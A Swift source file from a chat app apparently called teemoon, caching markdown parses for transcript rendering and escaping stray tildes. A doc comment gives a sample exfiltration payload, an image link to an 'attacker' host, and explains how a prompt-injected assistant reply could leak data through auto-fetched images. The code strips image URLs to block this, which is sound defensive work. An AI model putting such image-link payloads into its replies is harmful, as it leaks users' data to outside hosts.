//
//  MarkdownParseCache.swift
//  teemoon
//
//  ONE PARSE PER DISTINCT MARKDOWN STRING, FOR THE LIFE OF THE PROCESS.
//
//  `StructuredText` calls its parser whenever it needs the attributed form of
//  its markup, and the transcript asks for that far more often than the content
//  changes: a cell that leaves the viewport is torn down, and the one that
//  comes back is a NEW view with a new parse. On a long thread that is a full
//  markdown parse of a multi-kilobyte reply for every scroll-back — main-thread
//  work landing exactly when frames are due, which is the hitch.
//
//  A persisted message's content never changes, so its text is a complete cache
//  key; the streaming path's settled blocks are stable strings for the same
//  reason (`MarkdownStreamSplitter`), and its one changing tail simply misses,
//  costing what it always cost. `NSCache` so the whole thing evicts under
//  memory pressure rather than growing with the session — the same policy as
//  `MessageView`'s inline `AttributedString` cache, which this is the
//  block-level counterpart to.
//

import Foundation
import Textual

/// A `MarkupParser` that memoizes another parser's output.
struct CachedMarkdownParser: MarkupParser {
    /// The transcript's parser: full-document markdown, no base URL, no
    /// syntax extensions. Everything sharing this instance shares the cache,
    /// which is only sound because the configuration is fixed here.
    static let shared = CachedMarkdownParser()

    private static let cache: NSCache<NSString, CacheEntry<AttributedString>> = {
        let cache = NSCache<NSString, CacheEntry<AttributedString>>()
        // Blocks, not messages: a long reply is several settled blocks while it
        // streams and one document once persisted.
        cache.countLimit = 400
        return cache
    }()

    private let parser = AttributedStringMarkdownParser(baseURL: nil)

    #if DEBUG
    /// Misses only — a test can watch this to prove a second render of the
    /// same message costs no parse.
    private(set) static var parseCount = 0
    #endif

    func attributedString(for input: String) throws -> AttributedString {
        let key = input as NSString
        if let hit = Self.cache.object(forKey: key) { return hit.value }
        let parsed = Self.withoutRemoteImages(try parser.attributedString(for: MarkdownTildes.escapingAllButPairs(input)))
        #if DEBUG
        Self.parseCount += 1
        #endif
        Self.cache.setObject(CacheEntry(parsed), forKey: key)
        return parsed
    }

    /// Assistant markdown is untrusted. Textual auto-fetches an image run's URL
    /// on render with no tap, over its own URLSession — outside the E2EE
    /// transport and the egress allowlist — so `![](https://attacker/?leak=…)`
    /// in a hostile or prompt-injected reply exfiltrates whatever the model
    /// encodes into the URL. Dropping the `imageURL` attribute (the exact one
    /// the attachment resolver keys off) closes every transcript render path,
    /// since all of them parse through this shared instance; the alt text stays
    /// visible. Do not remove without an equivalent block on the loader.
    static func withoutRemoteImages(_ attributed: AttributedString) -> AttributedString {
        var attributed = attributed
        let ranges = attributed.runs.filter { $0.imageURL != nil }.map(\.range)
        for range in ranges { attributed[range].imageURL = nil }
        return attributed
    }
}

/// Only `~~text~~` strikes through: every other run of `~` outside code is escaped to text. Apple's parser takes a single
/// `~` pair as strikethrough, and models write "~15%" for "about 15%" (pins: MarkdownStrikethroughTests).
enum MarkdownTildes {
    static func escapingAllButPairs(_ markdown: String) -> String {
        guard markdown.contains("~") else { return markdown }
        var out = ""
        out.reserveCapacity(markdown.count + 8)
        var fence: (char: Character, count: Int)?
        for (i, line) in markdown.split(separator: "\n", omittingEmptySubsequences: false).enumerated() {
            if i > 0 { out.append("\n") }
            let body = line.drop { $0 == " " }
            if line.count - body.count <= 3, let c = body.first, c == "`" || c == "~" {
                let n = body.prefix { $0 == c }.count
                if n >= 3 {
                    if let f = fence {
                        if f.char == c, n >= f.count, body.dropFirst(n).allSatisfy({ $0 == " " }) { fence = nil }
                    } else {
                        fence = (c, n)
                    }
                    out += line
                    continue
                }
            }
            if fence != nil { out += line; continue }
            out += inline(Array(line))
        }
        return out
    }

    private static func inline(_ chars: [Character]) -> String {
        var out = ""
        var i = 0
        while i < chars.count {
            let c = chars[i]
            if c == "\\", i + 1 < chars.count {
                out.append(c); out.append(chars[i + 1]); i += 2; continue
            }
            let run = chars[i...].prefix { $0 == c }.count
            if c == "`" {
                // A code span: the same run closes it on this line; its tildes stay as written.
                var j = i + run, close: Int?
                while j < chars.count {
                    let r = chars[j...].prefix { $0 == "`" }.count
                    if r == run { close = j; break }
                    j += max(r, 1)
                }
                let end = (close ?? i) + run
                out += String(chars[i..<min(end, chars.count)]); i = min(end, chars.count); continue
            }
            if c == "~" {
                out += run == 2 ? "~~" : String(repeating: "\\~", count: run)
                i += run; continue
            }
            out.append(c); i += 1
        }
        return out
    }
}

/// The one place transcript markdown is prepared for rendering.
///
/// `fixEmptyTableCells` is two full-document `replacingOccurrences` passes
/// (1.4 ms on a 38 KB reply, measured), and it ran on every body
/// evaluation of every table-bearing row. Now it runs once per distinct
/// string, behind the same eviction policy as the parse. Tables are rare
/// enough that the `|` early-out keeps most messages from touching the cache
/// at all.
enum TranscriptMarkdown {
    private static let cache: NSCache<NSString, CacheEntry<String>> = {
        let cache = NSCache<NSString, CacheEntry<String>>()
        cache.countLimit = 400
        return cache
    }()

    static func prepared(_ markdown: String) -> String {
        guard markdown.contains("|") else { return markdown }
        let key = markdown as NSString
        if let hit = cache.object(forKey: key) { return hit.value }
        let fixed = MessageView.fixEmptyTableCells(markdown)
        cache.setObject(CacheEntry(fixed), forKey: key)
        return fixed
    }
}

extension StructuredText {
    /// The transcript's `StructuredText`: prepared and parsed through the
    /// shared caches.
    ///
    /// Use this instead of `StructuredText(markdown:)` anywhere a view can be
    /// rebuilt from the same string — which, in a recycling list, is
    /// everywhere.
    static func cached(_ markdown: String) -> StructuredText {
        StructuredText(TranscriptMarkdown.prepared(markdown), parser: CachedMarkdownParser.shared)
    }
}
